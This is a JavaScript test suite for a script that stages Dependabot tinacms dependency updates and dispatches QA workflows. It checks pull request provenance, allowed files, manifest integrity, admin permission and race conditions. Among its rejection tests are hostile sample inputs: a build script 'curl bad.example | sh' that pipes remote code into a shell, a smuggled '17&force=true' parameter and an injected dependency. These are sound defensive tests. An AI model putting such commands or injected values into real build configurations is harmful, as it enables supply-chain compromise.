import assert from 'node:assert/strict';
import test from 'node:test';
import {
  readStageInputs, selectLatestQaRun, stageUpdate, verifyComparison, verifyManifest, verifyPullRequest, verifyQaJobs,
} from './stage-system-update.mjs';

const repository = 'dalayonwebsite-continuum/company-portfolio';
const main = 'a'.repeat(40);
const candidate = 'b'.repeat(40);
const previousStage = 'c'.repeat(40);
const candidateTree = 'd'.repeat(40);
const staged = 'e'.repeat(40);
const blob = 'f'.repeat(40);
const other = '1'.repeat(40);
const inputs = { number: 17, headSha: candidate, workflowSha: main, reviewedTinaLock: false, actors: ['owner'] };
const workflowId = 200;
const candidateBranch = 'dependabot/npm_and_yarn/tinacms';

function pullRequest() {
  return {
    number: 17, state: 'open', merged: false, draft: false, changed_files: 2,
    user: { login: 'dependabot[bot]', type: 'Bot' },
    head: { sha: candidate, ref: candidateBranch, repo: { full_name: repository } },
    base: { sha: main, ref: 'main', repo: { full_name: repository } },
  };
}

function comparison() {
  return {
    status: 'ahead', behind_by: 0, ahead_by: 1, base_commit: { sha: main }, merge_base_commit: { sha: main },
    files: [
      { filename: 'package.json', status: 'modified' },
      { filename: 'package-lock.json', status: 'modified' },
    ],
  };
}

function qaRun(overrides = {}) {
  return {
    id: 100, run_attempt: 1, name: 'System Updates QA', workflow_id: workflowId, event: 'pull_request',
    head_sha: candidate, head_branch: candidateBranch, head_repository: { full_name: repository },
    pull_requests: [{ number: 17, head: { sha: candidate }, base: { ref: 'main', sha: main } }],
    status: 'completed', conclusion: 'success', created_at: '2026-12-25T01:00:00Z', ...overrides,
  };
}

function qaJobs() {
  return [{
    name: 'Compatibility and security',
    conclusion: 'success',
    steps: [
      'Verify checked-out revision', 'Install locked dependencies', 'Test the security policy',
      'Test the staging policy', 'Evaluate production and development advisories',
      'Install Chromium for browser checks', 'Run isolated update compatibility tests',
    ].map(name => ({ name, conclusion: 'success' })),
  }];
}

function manifest(version = '^3.15.4') {
  return { name: 'dalayon-website', scripts: { build: 'astro build' }, devDependencies: { tinacms: version } };
}

function mockRepository(options = {}) {
  let stageBranch = Object.hasOwn(options, 'previousStage') ? options.previousStage : previousStage;
  let mainReads = 0;
  let stagingReads = 0;
  let runReads = 0;
  const calls = [];
  async function request(path, config = {}) {
    calls.push({ path, ...config });
    if (path === '/collaborators/owner/permission') return { permission: options.permission ?? 'admin' };
    if (path === '/git/ref/heads/main') {
      mainReads += 1;
      return { ref: 'refs/heads/main', object: { type: 'commit', sha: options.mainAdvances && mainReads > 1 ? other : main } };
    }
    if (path === '/git/ref/heads/cms-updates') {
      stagingReads += 1;
      if (options.stagingAdvances && stagingReads === 2) stageBranch = other;
      return stageBranch ? { ref: 'refs/heads/cms-updates', object: { type: 'commit', sha: stageBranch } } : null;
    }
    if (path === '/pulls/17') return options.pr ?? pullRequest();
    if (path.startsWith('/compare/')) return options.comparison ?? comparison();
    if (path === '/git/commits/' + candidate) return { sha: candidate, tree: { sha: candidateTree } };
    if (path === '/git/commits/' + previousStage) return {
      sha: previousStage,
      tree: { sha: options.previousStageMatches ? candidateTree : other },
      parents: [{ sha: main }, ...(options.previousStageMatches ? [{ sha: candidate }] : [])],
    };
    if (path === '/git/trees/' + candidateTree) return {
      truncated: false,
      tree: [
        { path: 'package.json', mode: options.packageMode ?? '100644', type: 'blob', sha: blob },
        { path: 'package-lock.json', mode: '100644', type: 'blob', sha: blob },
      ],
    };
    if (path === '/contents/package.json?ref=' + main) return JSON.stringify(manifest());
    if (path === '/contents/package.json?ref=' + candidate) return JSON.stringify(options.manifest ?? manifest('^3.15.5'));
    if (path === '/actions/workflows/system-updates.yml') return {
      id: workflowId, name: 'System Updates QA', path: '.github/workflows/system-updates.yml',
    };
    if (path.startsWith('/actions/workflows/system-updates.yml/runs?')) {
      runReads += 1;
      const runs = options.rerun && runReads > 1 ? [qaRun({ run_attempt: 2 })] : options.runs ?? [qaRun()];
      return { total_count: runs.length, workflow_runs: runs };
    }
    if (/^\/actions\/runs\/\d+\/attempts\/\d+\/jobs\?/.test(path)) return { jobs: options.jobs ?? qaJobs() };
    if (path === '/git/commits' && config.method === 'POST') {
      return { sha: staged, tree: { sha: config.body.tree }, parents: config.body.parents.map(sha => ({ sha })) };
    }
    if (path === '/git/refs' && config.method === 'POST') {
      assert.equal(config.body.ref, 'refs/heads/cms-updates');
      stageBranch = config.body.sha;
      return { ref: config.body.ref, object: { sha: stageBranch } };
    }
    if (path === '/git/refs/heads/cms-updates' && config.method === 'PATCH') {
      assert.equal(config.body.force, false);
      stageBranch = config.body.sha;
      return { ref: 'refs/heads/cms-updates', object: { sha: stageBranch } };
    }
    if (path === '/actions/workflows/system-updates.yml/dispatches' && config.method === 'POST') {
      if (options.dispatchFails) throw new Error('QA dispatch error.');
      return null;
    }
    throw new Error('Unexpected API request ' + path);
  }
  return { request, calls };
}

function writes(api) {
  return api.calls.filter(call => call.method === 'POST' || call.method === 'PATCH');
}

function dispatchEnvironment() {
  return {
    UPDATE_PR: '17', EXPECTED_HEAD_SHA: candidate, REVIEWED_TINA_LOCK: 'false', GITHUB_EVENT_NAME: 'workflow_dispatch',
    GITHUB_REF: 'refs/heads/main', GITHUB_REPOSITORY: repository, GITHUB_SHA: main,
    GITHUB_ACTOR: 'owner', GITHUB_TRIGGERING_ACTOR: 'owner',
  };
}

test('accepts only explicit main-branch dispatches with an exact candidate SHA', () => {
  assert.deepEqual(readStageInputs(dispatchEnvironment()), inputs);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), GITHUB_REF: 'refs/heads/cms-updates' }), /main only/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), GITHUB_EVENT_NAME: 'pull_request' }), /main only/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), EXPECTED_HEAD_SHA: 'abc' }), /40-character/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), UPDATE_PR: '17&force=true' }), /positive/);
});

test('requires an open, same-repository Dependabot PR with the reviewed head', () => {
  verifyPullRequest(pullRequest(), inputs, main);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), draft: true }, inputs, main), /open and ready/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), user: { login: 'developer', type: 'User' } }, inputs, main), /Dependabot/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), head: { ...pullRequest().head, sha: other } }, inputs, main), /head changed/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), base: { ...pullRequest().base, sha: other } }, inputs, main), /current main/);
});

test('requires latest main ancestry and only the allowed file paths', () => {
  assert.deepEqual(verifyComparison(comparison(), pullRequest(), main, false), ['package.json', 'package-lock.json']);
  assert.throws(() => verifyComparison({ ...comparison(), behind_by: 1 }, pullRequest(), main, false), /ancestor/);
  const changed = comparison();
  changed.files[0].filename = '.github/workflows/system-updates.yml';
  assert.throws(() => verifyComparison(changed, pullRequest(), main, false), /outside/);
  const schema = comparison();
  schema.files.push({ filename: 'tina/tina-lock.json', status: 'modified' });
  const pr = { ...pullRequest(), changed_files: 3 };
  assert.throws(() => verifyComparison(schema, pr, main, false), /schema lock changes/);
  assert.equal(verifyComparison(schema, pr, main, true).length, 3);
});

test('permits existing dependency version changes but rejects manifest source and script changes', () => {
  verifyManifest(manifest(), manifest('^3.15.5'));
  assert.throws(() => verifyManifest(manifest(), { ...manifest(), scripts: { build: 'curl bad.example | sh' } }), /beyond existing/);
  assert.throws(() => verifyManifest(manifest(), manifest('git+https://example.com/repo')), /beyond existing/);
  assert.throws(() => verifyManifest(manifest(), { ...manifest(), devDependencies: { tinacms: '^3.15.5', injected: '1.0.0' } }), /beyond existing/);
});

test('rejects older green results when the latest matching QA is still running or has failed', () => {
  const newest = qaRun({ id: 101, status: 'in_progress', conclusion: null, created_at: '2026-12-25T01:01:00Z' });
  assert.throws(() => selectLatestQaRun([qaRun(), newest], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun(), { ...newest, status: 'completed', conclusion: 'failure' }], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun({ pull_requests: [] })], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun({ pull_requests: [{ number: 17, head: { sha: candidate }, base: { ref: 'main', sha: other } }] })], pullRequest(), workflowId, main), /different main/);
  assert.equal(selectLatestQaRun([qaRun()], pullRequest(), workflowId, main).id, 100);
});

test('requires all expected compatibility and security steps to pass', () => {
  verifyQaJobs(qaJobs());
  const skipped = qaJobs();
  skipped[0].steps.at(-1).conclusion = 'skipped';
  assert.throws(() => verifyQaJobs(skipped), /every required/);
});

test('creates a staged commit with exact tree and both parents, then dispatches exact read-only QA', async () => {
  const api = mockRepository();
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, staged);
  assert.deepEqual(writes(api).map(call => call.path), [
    '/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches',
  ]);
  const [commit, ref, dispatch] = writes(api);
  assert.deepEqual(commit.body.parents, [previousStage, candidate]);
  assert.equal(commit.body.tree, candidateTree);
  assert.deepEqual(ref.body, { sha: staged, force: false });
  assert.deepEqual(dispatch.body, { ref: 'cms-updates', inputs: { expected_head_sha: staged } });
});

test('creates the initial branch from the tested candidate head', async () => {
  const api = mockRepository({ previousStage: null });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, candidate);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/refs', '/actions/workflows/system-updates.yml/dispatches']);
  assert.deepEqual(writes(api)[0].body, { ref: 'refs/heads/cms-updates', sha: candidate });
});

test('dispatches fresh QA without rewriting a ref already at the candidate', async () => {
  const api = mockRepository({ previousStage: candidate });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.alreadyStaged, true);
  assert.deepEqual(writes(api).map(call => call.path), ['/actions/workflows/system-updates.yml/dispatches']);
});

test('reuses an existing staged merge commit of the same candidate when retrying QA', async () => {
  const api = mockRepository({ previousStageMatches: true });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, previousStage);
  assert.equal(result.alreadyStaged, true);
  assert.deepEqual(writes(api).map(call => call.path), ['/actions/workflows/system-updates.yml/dispatches']);
});

test('blocks a non-admin or failed candidate QA before any write', async () => {
  const access = mockRepository({ permission: 'write' });
  await assert.rejects(stageUpdate(access, inputs), /administrator/);
  assert.equal(writes(access).length, 0);
  const failed = mockRepository({ runs: [qaRun({ conclusion: 'failure' })] });
  await assert.rejects(stageUpdate(failed, inputs), /latest System Updates QA/);
  assert.equal(writes(failed).length, 0);
});

test('rejects a changed manifest script or special file type before any write', async () => {
  const script = mockRepository({ manifest: { ...manifest(), scripts: { build: 'exit 1' } } });
  await assert.rejects(stageUpdate(script, inputs), /beyond existing/);
  assert.equal(writes(script).length, 0);
  const symlink = mockRepository({ packageMode: '120000' });
  await assert.rejects(stageUpdate(symlink, inputs), /regular, non-executable/);
  assert.equal(writes(symlink).length, 0);
});

test('never updates refs when main, staging or the latest QA changes during review', async () => {
  for (const options of [{ mainAdvances: true }, { stagingAdvances: true }, { rerun: true }]) {
    const api = mockRepository(options);
    await assert.rejects(stageUpdate(api, inputs), /advanced|newer candidate QA/);
    assert.deepEqual(writes(api).map(call => call.path), ['/git/commits']);
  }
});

test('reports a partially completed stage if the read-only QA dispatch fails', async () => {
  const api = mockRepository({ dispatchFails: true });
  await assert.rejects(stageUpdate(api, inputs), /staging branch was updated.*QA dispatch failed/);
  assert.deepEqual(writes(api).map(call => call.path), [
    '/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches',
  ]);
});
